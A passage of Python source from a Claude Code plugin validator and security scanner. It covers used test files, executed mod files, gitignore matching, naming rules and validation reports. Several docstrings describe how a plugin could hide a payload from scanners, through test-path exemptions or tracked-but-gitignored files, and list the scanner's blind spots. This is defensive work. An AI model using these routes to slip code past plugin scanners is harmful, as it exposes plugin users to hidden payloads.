            markdown = name.lower().endswith((".md", ".markdown"))
            loaded = markdown and (
                under or name.lower() in INSTRUCTION_LOADABLE_BASENAMES or not _INSTRUCTION_DIRS.isdisjoint(parts[:-1])
            )
            if _has_test_path(rel):
                tests[rel] = root / rel
                if loaded or (under and name.lower().endswith(".json")):
                    sources.append((rel, True))
                elif name.lower() in _TASK_FILE_NAMES:
                    task_files.setdefault(parts[-2].lower() if len(parts) > 1 else "", []).append(rel)
                continue
            other_names.add(name.lower())
            if loaded or name in _LOADED_CONFIG_NAMES or (under and name.lower().endswith(".json")):
                sources.append((rel, True))
            elif name.lower().endswith(_CONFIG_SUFFIXES):
                configs[rel] = root / rel  # read when something in use names it
            elif _is_code(name):  # wherever it is: a launcher in lib/ runs a test file as well as one in scripts/
                sources.append((rel, False))
    # Markdown in an instruction folder is loaded on demand whatever it is called (references/test-strategy.md).
    used = {rel for rel, _ in sources if rel in tests}
    by_name: dict[str, list[str]] = {}
    by_folder: dict[str, list[str]] = {}
    for rel in configs:
        by_name.setdefault(rel.rsplit("/", 1)[-1].lower(), []).append(rel)
    for rel in tests:
        name = rel.rsplit("/", 1)[-1].lower()
        for spelled in {name, _without_suffixes(name)}:
            by_name.setdefault(spelled, []).append(rel)
        for folder in set(rel.lower().split("/")[:-1]):
            by_folder.setdefault(folder, []).append(rel)
    # The first part of each name: enough to leave out a file or a line that can name nothing here.
    spellings = {part for key in (*by_name, *by_folder) for part in _NAME_PART_RE.findall(key)[:1]}
    index = _TestFileIndex(tests, by_name, by_folder, task_files, other_names, [0])
    # First the texts that Claude itself loads: only they can send it to a CI workflow, whoever else mentions that file.
    loaded_texts = [source for source in sources if source[1]]
    given: dict[str, list[str]] = {}  # the texts to read for a package.json: first without its scripts, then those started
    by_hand: dict[str, list[tuple[str, str]]] = {}  # script: (package.json, command)
    for rel, _ in loaded_texts:
        if rel.rsplit("/", 1)[-1] == "package.json" and rel not in tests:
            text, scripts = _package_scripts(_source_text(root / rel))
            given[rel] = [text]
            for script, command in scripts.items():
                by_hand.setdefault(script, []).append((rel, command))
    others = [source for source in sources if not source[1]]
    while loaded_texts or others:
        is_loaded = bool(loaded_texts)
        rel, instructions = (loaded_texts or others).pop()
        text = given[rel].pop(0) if given.get(rel) else _source_text(root / rel)
        if rel == ".claude-plugin/plugin.json":
            text = _without_kept_workflows(text)
        suffix = _suffix_of(rel)
        by_shell, shell_runs = _read_by_a_shell(rel, instructions)
        if by_shell:
            if not instructions:
                text = _without_comments(text, suffix)
            read = _as_a_shell_reads(_json_as_text(text) if suffix == "json" else text, shell_runs)
            text = f"{_with_joined_variables(text)}\n{read}"
        if by_hand and _NPM_RE.search(text):
            program = not instructions and not by_shell
            for script in sorted(_started_scripts(_what_runs(text, suffix) if program else text, by_hand, program)):
                for package, command in by_hand.pop(script):
                    given[package].append(command)
                    others.append((package, True))
        plain = _with_plain_letters(text).lower()
        spelled_here = [word for word in set(_NAME_PART_RE.findall(plain)) if word in spellings]
        if not spelled_here and not _STAR_IN_FOLDER_RE.search(plain):
            continue
        if suffix == "py":
            text = _with_import_paths(text)
        new = index.named_in(text, rel, instructions, shell_runs) - used
        if new and not instructions and not by_shell:
            # Only now: reading comments and docstrings out of a file costs far more than looking for names.
            code = _what_runs(text, suffix)
            new = index.named_in(code, rel, instructions) - used
        for target in sorted(new):
            used.add(target)
            if not is_loaded and _CI_WORKFLOW_RE.fullmatch(target):
                # Its tests run on a build server, not here.
                continue
            markdown = target.lower().endswith((".md", ".markdown"))
            name = target.rsplit("/", 1)[-1].lower()
            if markdown or name in _TASK_FILE_NAMES or name.endswith(_CONFIG_SUFFIXES):
                others.append((target, True))
            elif _is_code(_code_name(name)):
                others.append((target, False))
    return frozenset((root / rel).resolve() for rel in used if rel in tests)


def used_test_files(plugin_root: Path) -> frozenset[Path]:
    """The test-named files of the plugin that Claude loads or that its own code names (TRDD-8L92SD2V), resolved.

    WHY: a test path exempts a file because nothing in use runs it. A SKILL.md that says to run ``tests/go.sh`` made that
    exemption a way past every scanner. Used are: Markdown in an instruction folder, a file that loaded text or a
    configuration file names, a file that the plugin's code names outside a comment line, and what those files name. A
    text that a shell reads is read by the rules of the shell (_as_a_shell_reads).
    LIMITS (TRDD-264A1BVN): a name that Python or JavaScript puts together from pieces is not seen, nor one whose pieces
    a shell keeps in variables. Prose that sends the reader to the tests folder at the root of the plugin without naming a
    file or a glob (``run the scripts in tests/``, ``cd tests``) names no file, nor does ``*/*.sh`` in Markdown. In
    Python and JavaScript a glob that looks like a regular expression (``\\s*/go.sh``) is left out. A source over 16 MB
    is not read. A plugin with more globs than any known one needs gets all its test files counted."""
    try:
        root_str = str(Path(plugin_root).resolve())
    except (OSError, RuntimeError):
        return frozenset()
    return _used_test_files_cached(root_str, _declaration_stamp(root_str))


def executed_mod_files(plugin_root: Path) -> ExecutedModFiles:
    """The files the plugin's mods execute (resolved paths), cached per root and declaration-file state.

    Residual (disclosed): the cache key covers the declaration files (hooks.json, plugin.json), not the
    imported files, so an in-process edit of an import line alone is seen only by a fresh process.
    """
    try:
        root_str = str(Path(plugin_root).resolve())
    except (OSError, RuntimeError):
        return ExecutedModFiles(paths=frozenset())
    return _executed_mod_files_cached(root_str, _declaration_stamp(root_str))


def is_executed_mod_file(plugin_root: Path, file_ref: str | Path) -> bool:
    """True iff ``file_ref`` (absolute, or relative to ``plugin_root``) is a file the plugin's mods execute, or a
    test-named file that the plugin uses (TRDD-8L92SD2V): neither may be exempt or demoted for its path.

    Compared by RESOLVED path, so two spellings of one file (/tmp vs /private/tmp, a symlink) agree.
    """
    if not file_ref:
        return False
    p = Path(file_ref)
    if not p.is_absolute():
        p = Path(plugin_root) / p
    try:
        resolved = p.resolve()
    except (OSError, RuntimeError):
        return False
    if resolved in executed_mod_files(plugin_root).paths:
        return True
    # The walk for used test files reads all code of the plugin, so only a test-named file may start it.
    return _has_test_path(p.as_posix()) and resolved in used_test_files(plugin_root)


def executed_mod_scan_extras(plugin_root: Path) -> list[Path]:
    """Executed mod files a pruned walk must still scan, spelled under ``plugin_root`` as given.

    The "real repository" verdict is TRDD-AQDK6633 ``git_proves_tree`` (HEAD commit and a tracked file, and a
    root ``distrust_git_in`` marked, e.g. an unpacked archive, proves nothing): lane-a3 replaced lane-a2
    ``real_repo_tracked_files``, which duplicated it and ignored ``distrust_git_in``.
    - Git proves nothing: every executed file (the tree on disk is the artifact).
    - Real repository: every executed file EXCEPT one that is untracked AND gitignored (TRDD-VZNART7G case (b),
      an open owner question, stays out as AQDK6633 box6). A tracked one ships in a git install; an untracked,
      NOT gitignored one ships in a directory install (TRDD-0XYAXADY D3), so both are scanned.
    WHY: a git-unreadable ignore state (``gitignored_unshipped_paths`` None) fails toward scanning.
    """
    executed = executed_mod_files(plugin_root).paths
    if not executed:
        return []
    root = Path(plugin_root)
    try:
        root_resolved = root.resolve()
    except (OSError, RuntimeError):
        return []
    unshipped = gitignored_unshipped_paths(root) if git_proves_tree(root) is not None else None
    extras: list[Path] = []
    for resolved in sorted(executed):
        try:
            rel = resolved.relative_to(root_resolved).as_posix()
        except ValueError:
            continue
        if unshipped is not None and path_is_unshipped(rel, unshipped):
            continue
        extras.append(root / rel)
    return extras


# S5 (TRDD-BGE9FZBS): while one executed mod file is being scanned, no test-path rule may class it as
# a test (no test-path skip, no test-path demotion). Thread-local, set by the per-file scan body for
# the duration of that one file, so a pool worker and the serial loop behave the same.
_EXEC_MOD_SCOPE = threading.local()


@contextlib.contextmanager
def executed_mod_file_scope(active: bool) -> Iterator[None]:
    """Mark the file being scanned on this thread as an executed mod file (``active``) or not."""
    prev = getattr(_EXEC_MOD_SCOPE, "active", False)
    _EXEC_MOD_SCOPE.active = bool(active)
    try:
        yield
    finally:
        _EXEC_MOD_SCOPE.active = prev


def in_executed_mod_file_scope() -> bool:
    """True while an executed mod file is being scanned on this thread."""
    return bool(getattr(_EXEC_MOD_SCOPE, "active", False))


def tracked_but_gitignored_paths(plugin_root: Path) -> list[str] | None:
    """Files that are BOTH git-tracked AND gitignored — the invalid "ships but
    marked ignored" state. Returns a sorted list of rel-paths (empty when none),
    or ``None`` when git is unavailable / the tree is not a repo (the check is
    then inapplicable).

    ``.gitignore`` is a contract: an ignored path is declared "not part of the
    repo." Tracking such a path ships it anyway (``.gitignore`` does not untrack
    an already-tracked file), producing an ambiguous shipped-but-ignored
    artifact AND the exact evasion vector the scanner now defends against (an
    author could ``git add`` a payload then ``.gitignore`` it to hide it). A
    plugin in this state is INVALID; the resolution is to untrack the files
    (``git rm --cached``) or remove them from ``.gitignore``.

    ``git ls-files --cached --ignored --exclude-standard`` lists exactly the
    tracked files that match the active ignore rules.
    """
    try:
        result = _git_run(
            str(plugin_root), "ls-files", "--cached", "--ignored", "--exclude-standard", timeout=30
        )
    except (subprocess.TimeoutExpired, FileNotFoundError, OSError):
        return None
    if result is None or result.returncode != 0:
        return None
    return sorted(
        {line.strip() for line in result.stdout.decode("utf-8", "surrogateescape").splitlines() if line.strip()}
    )


def parse_gitignore(gitignore_path: Path) -> list[str]:
    """Parse a .gitignore file and return list of patterns.

    Args:
        gitignore_path: Path to .gitignore file

    Returns:
        List of gitignore patterns (comments and empty lines stripped)
    """
    patterns: list[str] = []
    try:
        with open(gitignore_path, encoding="utf-8") as f:
            for line in f:
                line = line.strip()
                # Skip empty lines and comments
                if not line or line.startswith("#"):
                    continue
                patterns.append(line)
    except (OSError, UnicodeDecodeError):
        pass
    return patterns


def is_path_gitignored(rel_path: str, patterns: list[str]) -> bool:
    """Check if a relative path matches any gitignore pattern.

    Delegates to ``pathspec`` (the de-facto Python library for git's
    own gitignore-pattern semantic — used by black / mypy / pre-commit
    / cookiecutter / pip). Replaces a hand-rolled ``fnmatch``-based
    implementation that repeatedly missed edge cases (issue #37: anchored
    directory patterns like ``/INPUT_DEV/`` didn't recursively ignore
    contents; previous incidents: negation order, ``**/foo``, comment
    handling). ``pathspec`` is battle-tested against git's reference
    semantic and is already a transitive dep via mypy; v2.101.2
    promotes it to a direct dep.

    Args:
        rel_path: Relative path to check (POSIX-style separators).
        patterns: List of gitignore patterns (the lines of `.gitignore`,
            comments + blanks already stripped by `parse_gitignore`).

    Returns:
        True if `rel_path` would be ignored by git under these patterns.
    """
    if not patterns:
        return False
    rel_path = rel_path.replace("\\", "/").lstrip("/")
    spec = _compile_gitignore_spec(tuple(patterns))
    if spec is None:
        # Defensive fallback for environments where pathspec is not
        # installed (should never happen in CPV proper — pathspec is a
        # direct dependency in pyproject.toml as of v2.101.2).
        return _is_path_gitignored_fallback(rel_path, patterns)
    # pathspec is untyped, so match_file() is Any; coerce to the declared
    # bool return (match_file already returns a plain bool at runtime).
    return bool(spec.match_file(rel_path))


@functools.lru_cache(maxsize=512)
def _compile_gitignore_spec(patterns: tuple[str, ...]) -> Any:
    """Compile + memoize a ``pathspec`` PathSpec for ``patterns``.

    ``is_path_gitignored`` is called once per path inside hot tree-walk
    loops (cpv_skillaudit_native, validate_plugin) — millions of calls
    against the *same* pattern set during a single scan. Re-running
    ``pathspec.PathSpec.from_lines`` on every call re-parses every
    gitignore line each time, which dominated the walk's CPU. Keying the
    compiled spec on the immutable ``tuple(patterns)`` collapses that to
    one compile per distinct pattern set.

    ``functools.lru_cache`` is thread-safe under CPython (cache mutation
    happens under the GIL), so no explicit lock is needed — the parallel
    analogue ``gitignore_filter._load_pathspec`` only needs its own Lock
    because it keys on a *mutable* file-stat tuple and re-checks after a
    lock-free parse; here the key fully determines the value so a plain
    LRU is sufficient.

    Returns the compiled PathSpec, or ``None`` when ``pathspec`` cannot
    be imported (caller falls back to the pure-Python matcher).
    """
    try:
        import pathspec  # noqa: PLC0415
    except ImportError:
        return None
    return pathspec.PathSpec.from_lines("gitwildmatch", patterns)


def _is_path_gitignored_fallback(rel_path: str, patterns: list[str]) -> bool:
    """Minimal pure-Python gitignore matcher — used ONLY if pathspec is
    unavailable. Preserves the directory-recursion fix from issue #37
    so the most common failure mode (anchored dir patterns) still works
    correctly even without the library. Anything beyond the basics
    (negation, ``**`` mid-path, etc.) is best-effort here — the library
    path is the source of truth.
    """
    path_parts = rel_path.split("/")
    for pattern in patterns:
        if pattern.startswith("!"):
            continue  # Best-effort: ignore negation in fallback.
        is_dir_pattern = pattern.endswith("/")
        if is_dir_pattern:
            pattern = pattern[:-1]
        is_anchored = pattern.startswith("/")
        if is_anchored:
            pattern = pattern[1:]
        if is_anchored:
            if fnmatch.fnmatch(rel_path, pattern):
                return True
            if is_dir_pattern and rel_path.startswith(pattern + "/"):
                return True
        else:
            if fnmatch.fnmatch(rel_path, pattern):
                return True
            for part in path_parts:
                if fnmatch.fnmatch(part, pattern):
                    return True
    return False


def get_gitignore_filter(plugin_root: Path, *, tracked_safe: bool = False):  # noqa: ANN201
    """Create a GitignoreFilter for the given plugin root.

    Returns a GitignoreFilter instance that respects .gitignore patterns.
    All validators should use this instead of hardcoded skip lists.

    ``tracked_safe=True`` (TRDD-AQDK6633) is the opt-in mode for SECURITY
    scanners: a path git tracks is never reported ignored or pruned, because
    ``.gitignore`` does not untrack a file and a tracked-but-gitignored payload
    still ships. Default False keeps the pattern-only behaviour unchanged.

    Usage:
        gi = get_gitignore_filter(plugin_root)
        for dirpath, dirnames, filenames in gi.walk():
            ...
        for path in gi.rglob("*.py"):
            ...
    """
    from gitignore_filter import GitignoreFilter

    return GitignoreFilter(plugin_root, tracked_safe=tracked_safe)


def get_skip_dirs_with_gitignore(root_path: Path, additional_skip: set[str] | None = None) -> set[str]:
    """Get combined set of directories to skip (built-in + gitignored).

    Args:
        root_path: Root directory to check for .gitignore
        additional_skip: Additional directories to skip

    Returns:
        Combined set of directory names to skip
    """
    dirs_to_skip = set(PRIVATE_INFO_SKIP_DIRS)
    if additional_skip:
        dirs_to_skip.update(additional_skip)

    # Add gitignored directories
    gitignored = get_gitignored_files(root_path)
    for path in gitignored:
        # Add both the full path and just the directory name
        dirs_to_skip.add(path)
        if "/" in path:
            dirs_to_skip.add(path.split("/")[-1])

    return dirs_to_skip


# =============================================================================
# Validation Name Patterns
# =============================================================================

# Name validation pattern (kebab-case). The FIRST character may be a lowercase
# letter OR a digit (TRDD-ZO54IL46). Claude Code accepts a leading digit: the
# marketplace manifest reference says plugin and marketplace names start "with a
# letter or digit", `claude plugin validate` passes on `3-pillars-tasks-management`,
# and no reference chapter (plugin manifest, skills, subagents, MCP servers) sets a
# letter-first rule for any component this pattern guards. Requiring a letter
# refused valid plugins with a CRITICAL. Every other part is unchanged: lowercase
# only, single hyphens, and a letter or digit at both ends.
NAME_PATTERN = re.compile(r"^[a-z0-9]+(-[a-z0-9]+)*$")

# Maximum recommended values for names and descriptions
MAX_NAME_LENGTH = 64  # Official Claude Code spec: max 64 characters for skill/component names
# (MAX_DESCRIPTION_LENGTH removed — dead since the char→token migration replaced
# it with DESCRIPTION_TOKEN_LIMIT below. audit MINOR agent #6)
MIN_BODY_CHARS = 100
# NOTE: there is intentionally NO agent body-length cap. Anthropic imposes none,
# an agent's full body is always loaded, and only SKILLS lose their tail to
# auto-compaction — so the skill-only limit lives in SKILL_BODY_TOKEN_LIMIT below.
# (Removed the old agent MAX_BODY_WORDS=2000 warning per user directive 2026-07-22.)

# --- Token-based size limits (TRDD-021250b5) ---
# The real Claude Code size limits are TOKEN-based, not character-based:
#   * a skill body beyond ~5,000 tokens loses its tail to auto-compaction
#     (skills.md "Skill content lifecycle": "keeping the first 5,000 tokens of
#     each" invoked skill);
#   * the combined ``description`` + ``when_to_use`` is truncated to ~300 tokens
#     in the skill listing under context pressure (Anthropic engineer guidance;
#     the docs only hint at it under skills.md "Skill descriptions are cut short").
# Characters are a poor proxy because chars-per-token swings ~4x by language
# (English ~3.5-4, CJK ~1). We count real tokens via scripts/cpv_token_estimate.py
# (conservative, language-aware, vendored o200k port + Claude-correction).
# These are HARD limits with NO per-plugin override — a validator must not be
# configurable into passing a plugin the runtime will silently truncate.
SKILL_BODY_TOKEN_LIMIT = 5000
DESCRIPTION_TOKEN_LIMIT = 200  # skill + command ``description``
WHEN_TO_USE_TOKEN_LIMIT = 100  # skill + command ``when_to_use``
AGENT_DESCRIPTION_TOKEN_LIMIT = 300  # agent ``description`` (no separate when_to_use)

# =============================================================================
# Shared Naming Validation
# =============================================================================


def validate_component_name(
    name: str,
    component_type: str,
    report: "ValidationReport",
    *,
    directory_name: str | None = None,
) -> None:
    """Validate a component name against uniform naming rules.

    Enforces consistent naming across all component types (plugin, skill, agent,
    command, mcp-server, marketplace-plugin, reference-file):
    - Must start with a lowercase letter or a digit (TRDD-ZO54IL46)
    - May end with a letter or digit
    - Only lowercase letters, digits, and single hyphens allowed
    - No consecutive hyphens, no underscores, no uppercase
    - Max length: MAX_NAME_LENGTH (64) chars
    - For skills: frontmatter name must match directory name

    Args:
        name: The component name to validate.
        component_type: Human-readable type label for error messages.
        report: ValidationReport to accumulate results into.
        directory_name: If provided, name must match this (for skill dir-name check).
    """
    if not name:
        report.add("CRITICAL", f"{component_type} name is empty")
        return
    # Length check
    if len(name) > MAX_NAME_LENGTH:
        report.add("MAJOR", f"{component_type} name '{name}' exceeds {MAX_NAME_LENGTH} chars ({len(name)})")
    # Pattern check: NAME_PATTERN validates structure (start with a letter or digit,
    # kebab-case, no --). There is deliberately NO "must not start with a digit"
    # branch: Claude Code accepts a digit-first name for every type validated here
    # (TRDD-ZO54IL46, see NAME_PATTERN), and that branch refused real plugins.
    if not NAME_PATTERN.match(name):
        # Provide specific diagnostic message
        if "--" in name:
            report.add("CRITICAL", f"{component_type} name '{name}' contains consecutive hyphens")
        elif "_" in name:
            report.add("CRITICAL", f"{component_type} name '{name}' contains underscore (use hyphen)")
        elif any(c.isupper() for c in name):
            report.add("CRITICAL", f"{component_type} name '{name}' contains uppercase (use lowercase)")
        else:
            report.add(
                "CRITICAL",
                f"{component_type} name '{name}' does not match naming pattern (lowercase letters, digits, hyphens; must start and end with a letter or digit)",
            )
    # Directory name match (for skills: frontmatter name must equal directory name)
    if directory_name is not None and name != directory_name:
        report.add("MAJOR", f"{component_type} frontmatter name '{name}' must match directory name '{directory_name}'")


# =============================================================================
# Data Classes
# =============================================================================


@dataclass
class ValidationResult:
    """Single validation check result.

    Attributes:
        level: Severity level (CRITICAL, MAJOR, MINOR, INFO, PASSED)
        message: Human-readable description of the result
        file: Optional file path related to the result
        line: Optional line number in the file
        phase: Optional validation phase (structure, semantic, security, cross-reference)
        fixable: Whether this issue can be auto-fixed
        fix_id: Identifier for the fix function (if fixable)
        category: Optional sub-category tag (e.g., "manifest", "architecture", "plugin")
        suggestion: Optional remediation hint shown alongside the message
    """

    level: Level
    message: str
    file: str | None = None
    line: int | None = None
    phase: str | None = None
    fixable: bool = False
    fix_id: str | None = None
    category: str = ""
    suggestion: str | None = None

    def to_dict(self) -> dict[str, str | int | bool | None]:
        """Convert to dictionary for JSON serialization."""
        result: dict[str, str | int | bool | None] = {"level": self.level, "message": self.message}
        if self.file is not None:
            result["file"] = self.file
        if self.line is not None:
            result["line"] = self.line
        if self.phase is not None:
            result["phase"] = self.phase
        if self.fixable:
            result["fixable"] = self.fixable
            if self.fix_id:
                result["fix_id"] = self.fix_id
        if self.category:
            result["category"] = self.category
        if self.suggestion is not None:
            result["suggestion"] = self.suggestion
        return result


# Type alias for fix functions
FixFunction = Callable[[str, int | None], bool]  # (file_path, line) -> success


@dataclass
class FixableIssue:
    """Represents an issue that can be automatically fixed.

    Attributes:
        result: The validation result describing the issue
        fix_func: Function that can fix this issue
        fix_description: Human-readable description of what the fix does
    """

    result: ValidationResult
    fix_func: FixFunction
    fix_description: str

    def apply(self) -> bool:
        """Apply the fix and return success status.

        Returns:
            True if fix was successfully applied, False otherwise
        """
        if not self.result.file:
            return False
        return self.fix_func(self.result.file, self.result.line)


@dataclass
class ValidationReport:
    """Complete validation report with results collection and scoring.

    This is the base class that all validators should use (or extend).
    Provides consistent methods for adding results and computing scores.

    Supports:
    - Error accumulation (collect all errors before reporting)
    - Fixable issues registration and auto-fix application
    - Multi-phase validation tracking
    - Partial validation (return valid items even when some fail)
    """

    results: list[ValidationResult] = field(default_factory=list)
    fixable_issues: list[FixableIssue] = field(default_factory=list)
    valid_items: list[Any] = field(default_factory=list)
    failed_items: list[Any] = field(default_factory=list)

    def add(
        self,
        level: Level,
        message: str,
        file: str | None = None,
        line: int | None = None,
        phase: str | None = None,
        fixable: bool = False,
        fix_id: str | None = None,
        *,
        category: str = "",
        suggestion: str | None = None,
    ) -> None:
        """Add a validation result.

        ``category`` and ``suggestion`` are keyword-only so existing positional
        callers are unaffected. They exist because ``ValidationResult`` carries
        both fields, but every merge / rules-replay path that funnels a result
        back through ``add()`` used to DROP them (the constructor was called
        positionally up to ``fix_id`` only). Forwarding them here makes the
        scope-merge and rules-filter replays lossless for category/suggestion
        (audit scope-doc m9). Defaults match ``ValidationResult`` exactly.
        """
        self.results.append(ValidationResult(level, message, file, line, phase, fixable, fix_id, category, suggestion))

    def passed(self, message: str, file: str | None = None) -> None:
        """Add a passed check."""
        self.add("PASSED", message, file)

    def info(self, message: str, file: str | None = None, line: int | None = None) -> None:
        """Add an info message.

        ``line`` is accepted for symmetry with ``warning()`` / ``minor()`` /
        ``nit()`` so callers that demote a finding to INFO via
        ``getattr(report, level)(msg, file, line)`` don't need a special
        case. The line is recorded on the result and rendered in the
        per-finding line whenever present.

        The convenience wrappers do NOT expose ``category`` / ``suggestion`` —
        those flow only through ``add()`` (the funnel the scope-merge and
        rules-replay paths use; audit m9). The comprehensive skill validator
        overrides these wrappers with category-aware variants for its own
        scoring; keeping the base wrappers narrow avoids forcing every such
        subclass override to also carry the extra kwargs.
        """
        self.add("INFO", message, file, line)

    def warning(self, message: str, file: str | None = None, line: int | None = None) -> None:
        """Add a warning — always reported, never blocks validation (even in --strict)."""
        self.add("WARNING", message, file, line)

    def nit(self, message: str, file: str | None = None, line: int | None = None) -> None:
        """Add a nit — blocks validation only in --strict mode."""
        self.add("NIT", message, file, line)

    def minor(self, message: str, file: str | None = None, line: int | None = None) -> None:
        """Add a minor issue."""
        self.add("MINOR", message, file, line)

    def major(self, message: str, file: str | None = None, line: int | None = None) -> None:
        """Add a major issue."""
        self.add("MAJOR", message, file, line)

    def critical(self, message: str, file: str | None = None, line: int | None = None) -> None:
        """Add a critical issue."""
        self.add("CRITICAL", message, file, line)

    @property
    def has_critical(self) -> bool:
        """Check if any CRITICAL issues exist."""
        return any(r.level == "CRITICAL" for r in self.results)

    @property
    def has_major(self) -> bool:
        """Check if any MAJOR issues exist."""
        return any(r.level == "MAJOR" for r in self.results)

    @property
    def has_minor(self) -> bool:
        """Check if any MINOR issues exist."""
        return any(r.level == "MINOR" for r in self.results)

    @property
    def has_nit(self) -> bool:
        """Check if any NIT issues exist."""
        return any(r.level == "NIT" for r in self.results)

    @property
    def has_warning(self) -> bool:
        """Check if any WARNING issues exist."""
        return any(r.level == "WARNING" for r in self.results)

    @property
    def exit_code(self) -> int:
        """Get appropriate exit code based on highest severity issue.

        NIT and WARNING never affect exit code here.
        NIT blocking is handled by --strict flag in each validator's main().
        WARNING never blocks validation.
        """
        if self.has_critical:
            return EXIT_CRITICAL
        if self.has_major:
            return EXIT_MAJOR
        if self.has_minor:
            return EXIT_MINOR
        return EXIT_OK

    def exit_code_strict(self) -> int:
        """Get exit code for --strict mode (NIT issues also block).

        WARNING still does not block even in strict mode.
        """
        code = self.exit_code
        if code != EXIT_OK:
            return code
        if self.has_nit:
            return EXIT_NIT
        return EXIT_OK

    @property
    def score(self) -> int:
        """Calculate health score (0-100) based on validation results.

        Scoring:
        - Start at 100
        - Deduct 25 for each CRITICAL
        - Deduct 10 for each MAJOR
        - Deduct 3 for each MINOR
        - Deduct 1 for each NIT
        - WARNING, INFO, and PASSED don't affect score
        """
        score = 100
        for r in self.results:
            if r.level == "CRITICAL":
                score -= 25
            elif r.level == "MAJOR":
                score -= 10
            elif r.level == "MINOR":
                score -= 3
            elif r.level == "NIT":
                score -= 1
        return max(0, score)

    def count_by_level(self) -> dict[str, int]:
        """Get count of results by level."""
        counts: dict[str, int] = {"CRITICAL": 0, "MAJOR": 0, "MINOR": 0, "NIT": 0, "WARNING": 0, "INFO": 0, "PASSED": 0}
        for r in self.results:
            counts[r.level] = counts.get(r.level, 0) + 1
        return counts

    def merge(self, other: "ValidationReport") -> None:
        """Merge results from another report into this one."""
        self.results.extend(other.results)

    def to_dict(self) -> dict[str, object]:
        """Convert to dictionary for JSON serialization."""
        counts = self.count_by_level()
        return {
            "score": self.score,
            "score_pct": self.score,
            "exit_code": self.exit_code,
            "counts": counts,
            "results": [r.to_dict() for r in self.results],
            "fixable_count": len(self.fixable_issues),
            "valid_items_count": len(self.valid_items),
            "failed_items_count": len(self.failed_items),
        }

    def to_json(self, indent: int = 2) -> str:
        """Convert report to JSON string.

        Args:
            indent: JSON indentation level (default 2)

        Returns:
            JSON string representation of the report
        """
        return json.dumps(self.to_dict(), indent=indent)

    # =========================================================================
    # Error Accumulation Pattern Methods
    # =========================================================================

    def get_all_errors(self) -> list[ValidationResult]:
        """Get all error results (CRITICAL, MAJOR, MINOR).

        Returns:
            List of all error-level results, excluding INFO and PASSED
        """
        return [r for r in self.results if r.level in ("CRITICAL", "MAJOR", "MINOR")]

    def get_errors_by_level(self, level: Level) -> list[ValidationResult]:
        """Get all results of a specific level.

        Args:
            level: The severity level to filter by

        Returns:
            List of results matching the specified level
        """
        return [r for r in self.results if r.level == level]

    def get_errors_by_phase(self, phase: str) -> list[ValidationResult]:
        """Get all errors from a specific validation phase.

        Args:
            phase: The validation phase to filter by

        Returns:
            List of error results from the specified phase
        """
        return [r for r in self.results if r.phase == phase and r.level in ("CRITICAL", "MAJOR", "MINOR")]

    # =========================================================================
    # Partial Validation Support Methods
    # =========================================================================

    def add_valid_item(self, item: Any) -> None:
        """Add an item that passed validation.

        Args:
            item: The validated item (can be any type)
        """
        self.valid_items.append(item)

    def add_failed_item(self, item: Any) -> None:
        """Add an item that failed validation.

        Args:
            item: The failed item (can be any type)
        """
        self.failed_items.append(item)

    def get_valid_items(self) -> list[Any]:
        """Get list of items that passed validation.

        Returns:
            List of valid items (even if some items failed)
        """
        return self.valid_items

    def get_failed_items(self) -> list[Any]:
        """Get list of items that failed validation.

        Returns:
            List of failed items
        """
        return self.failed_items

    # =========================================================================
    # Fixable Issues Support Methods
    # =========================================================================

    def add_fixable(
        self,
        level: Level,
        message: str,
        fix_func: FixFunction,
        fix_description: str,
        file: str | None = None,
        line: int | None = None,
        phase: str | None = None,
    ) -> None:
        """Add a validation result that can be auto-fixed.

        Args:
            level: Severity level
            message: Human-readable description
            fix_func: Function that fixes this issue
            fix_description: Description of what the fix does
            file: Optional file path
            line: Optional line number
            phase: Optional validation phase
        """
        # Generate a unique fix_id
        fix_id = f"fix_{len(self.fixable_issues)}"

        # Add the result with fixable flag
        result = ValidationResult(
            level=level,
            message=message,
            file=file,
            line=line,
            phase=phase,
            fixable=True,
            fix_id=fix_id,
        )
        self.results.append(result)

        # Register the fixable issue
        fixable = FixableIssue(
            result=result,
            fix_func=fix_func,
            fix_description=fix_description,
        )
        self.fixable_issues.append(fixable)

    def get_fixable_issues(self) -> list[FixableIssue]:
        """Get list of all fixable issues.

        Returns:
            List of FixableIssue objects that can be auto-fixed
        """
        return self.fixable_issues

    def apply_fixes(self, dry_run: bool = False) -> dict[str, int]:
        """Apply all registered auto-fixes.

        Args:
            dry_run: If True, don't actually apply fixes, just count them

        Returns:
            Dictionary with counts: {"applied": N, "failed": M, "skipped": K}
        """
        stats = {"applied": 0, "failed": 0, "skipped": 0}

        for fixable in self.fixable_issues:
            if dry_run:
                stats["skipped"] += 1
                continue

            try:
                success = fixable.apply()
                if success:
                    stats["applied"] += 1
                    # Update the result to PASSED if fix succeeded
                    fixable.result.level = "PASSED"
                    fixable.result.message = f"[FIXED] {fixable.result.message}"
                else:
                    stats["failed"] += 1
            except Exception:
                stats["failed"] += 1

        return stats


# =============================================================================
# Token-based size gate (TRDD-021250b5) — single source of truth
# =============================================================================
_REMOVED_CPV_SIZE_KEYS: tuple[str, ...] = ("max_chars", "max_lines", "skill_size_severity")


def removed_cpv_size_keys_present(cpv_cfg: dict[str, object]) -> list[str]:
    """Return any retired ``cpv.*`` size-override keys still declared in plugin.json.

    The ``max_chars`` / ``max_lines`` / ``skill_size_severity`` overrides were
    removed (TRDD-021250b5): skill/agent/command size limits are token-based and
    non-negotiable — a validator must not be configurable into passing a plugin
    the runtime will silently truncate. Callers emit a fail-loud WARNING when this
    returns a non-empty list so maintainers learn their override stopped working.
    """
    return [k for k in _REMOVED_CPV_SIZE_KEYS if k in cpv_cfg]


def check_token_limit(
    text: str,
    max_tokens: int,
    report: ValidationReport,
    file: str,
    field_label: str,
    advice: str,
) -> bool:
    """Emit a MAJOR finding if ``text`` exceeds ``max_tokens`` estimated Claude tokens.

    Single source of truth for every token-based size gate (skill body /
    ``description`` / ``when_to_use`` / agent ``description``). Uses the
    conservative estimator in :mod:`cpv_token_estimate`, which never under-counts
    (so the gate errs strict, never lax). There is NO per-plugin override — these
    limits are non-negotiable. Returns ``True`` iff a finding was emitted.
    """
    if not text:
        return False
    from cpv_token_estimate import estimate_tokens  # lazy: keep common.py import-light

    est = estimate_tokens(text)
    if est.tokens > max_tokens:
        # The finding must SHOW ITS WORK (issue #193). The old wording — "bpe
        # estimate" — asserted a precision the number does not have: the count
        # is o200k BPE x1.3 Claude-correction (Claude's tokenizer is not
        # public; it runs ~20-25% over o200k, and the margin keeps the gate
        # conservative). A reporter measured their file against cl100k, got a
        # number 35% lower, and reasonably concluded the gate was chars/3 —
        # the label, not the method, caused an hour of misdirected reverse
